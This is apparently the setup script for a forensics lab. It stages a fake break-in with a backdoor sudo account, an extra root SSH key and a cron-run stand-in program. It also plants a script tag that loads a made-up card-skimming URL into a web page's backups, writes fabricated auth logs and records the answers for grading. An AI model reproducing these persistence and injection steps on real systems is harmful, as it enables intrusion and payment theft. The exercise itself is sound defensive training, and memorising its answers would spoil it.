#!/bin/bash
# An invented break-in. The "malicious" program only writes the time in a file.
set -e
svc=$(shuf -n1 -e photos printer scanner backup)-svc
ghost=$(shuf -n1 -e support helper monitor)$(shuf -i 2-9 -n1)
useradd -m -s /bin/bash "$svc"; echo "$svc:$svc" | chpasswd
useradd -m -s /bin/bash "$ghost"; usermod -aG sudo "$ghost"; echo "$ghost:$(od -An -N8 -tx1 /dev/urandom | tr -d ' ')" | chpasswd
lab-answer entry "$svc"

# The program and the task that brings it back every minute
C=/var/tmp/.cache; mkdir -p $C
cat > $C/helper <<'T'
#!/bin/bash
# This is a harmless program made for a lesson: it only writes the time in a file.
while true; do date >> /var/tmp/.cache/out; sleep 10; done
T
chmod 755 $C/helper; chown -R "$svc:$svc" $C
echo "* * * * * $svc flock -n $C/lock $C/helper" > /etc/cron.d/clean-cache; chmod 644 /etc/cron.d/clean-cache
sha256sum $C/helper | cut -d' ' -f1 > /run/lab/helper.sha

# Two keys that open the root account: one is Ada's, the other one is not
mkdir -p /root/.ssh; W=$(mktemp -d)
ssh-keygen -q -t ed25519 -N '' -C ada@lantern -f "$W/ada"; ssh-keygen -q -t ed25519 -N '' -C user@laptop -f "$W/evil"
cat "$W/ada.pub" "$W/evil.pub" > /root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys
cp "$W/ada.pub" "$W/evil.pub" /run/lab/; rm -rf "$W"

# Five nights of backups, at 03:00. The break-in is between two of them.
k=$(shuf -i 19-21 -n1); price=$(shuf -i 11-19 -n1); evil="http://$(shuf -n1 -e fast easy quick)-cards$(shuf -i 10-99 -n1).example/pay.js"
for d in 18 19 20 21 22; do
  b=/srv/backup/2026-12-$d; mkdir -p $b
  [ $d -le $k ] && { p=$((price - (k - d))); extra=""; } || { p=$price; extra="\n            + \"<script src=\\\\\"$evil\\\\\"></script>\""; }
  sed "s|@PRICE@|$p|; s|@EXTRA@|$extra|" /lab/App.java > $b/App.java; touch -d "2026-12-$d 03:00:00" $b/App.java
done
cp /srv/backup/2026-12-22/App.java /srv/site/App.java; rm /lab/App.java
lab-answer backup "2026-12-$k"
echo "$price" > /run/lab/price

# The records, in UTC
at() { date -u -d "2026-12-$k $1" '+%Y-%m-%dT%H:%M:%SZ'; }
h=$(shuf -i 20-23 -n1); m=$(shuf -i 10-39 -n1); s=$(shuf -i 10-59 -n1); ip=203.0.113.$(shuf -i 2-250 -n1)
{
  for d in 18 19 20 21 22; do for x in 08:12:09 17:40:31; do echo "2026-12-${d}T${x}Z lantern sshd[812]: Accepted publickey for root from 10.20.0.14 port 50122 ssh2: ada@lantern"; done
    for i in $(seq 25); do printf '2026-12-%sT%02d:%02d:%02dZ lantern sshd[933]: Failed password for %s from 198.51.100.%s port 41222 ssh2\n' $d $((RANDOM % 24)) $((RANDOM % 60)) $((RANDOM % 60)) "$(shuf -n1 -e admin root test oracle)" "$(shuf -i 2-250 -n1)"; done; done
  for i in 1 2 3; do echo "$(at "$h:$((m - 1)):$((10 + i * 5))") lantern sshd[1201]: Failed password for $svc from $ip port 40100 ssh2"; done
  echo "$(at "$h:$m:$s") lantern sshd[1204]: Accepted password for $svc from $ip port 40102 ssh2"
  echo "$(at "$h:$((m + 4)):05") lantern sudo: $svc : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/sbin/useradd -m $ghost"
  echo "$(at "$h:$((m + 6)):41") lantern sudo: $svc : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/nano /root/.ssh/authorized_keys"
  echo "$(at "$h:$((m + 9)):12") lantern sudo: $svc : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/nano /etc/cron.d/clean-cache"
  echo "$(at "$h:$((m + 15)):33") lantern sudo: $svc : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/nano /srv/site/App.java"
} | sort > /var/log/auth.log
lab-answer when "$(date -u -d "2026-12-$k $h:$m:$s" '+%Y-%m-%d %H:%M:%S')"
cat > /root/README.txt <<T
Hello. I am Ada, the administrator of this server. A customer says that the page
for paying does "something odd", so please have a look before you go home.

 - The only person who administers this machine is me. My key ends in ada@lantern.
 - The account $svc is used by a program of ours. We need it, but nobody has to log in with it.
 - The website is /srv/site/App.java. There is a copy of each night, at 03:00 UTC, in /srv/backup.
 - The records are in /var/log/auth.log, in UTC.
T
ssh-keygen -A >/dev/null
echo "$svc $ghost" > /run/lab/names
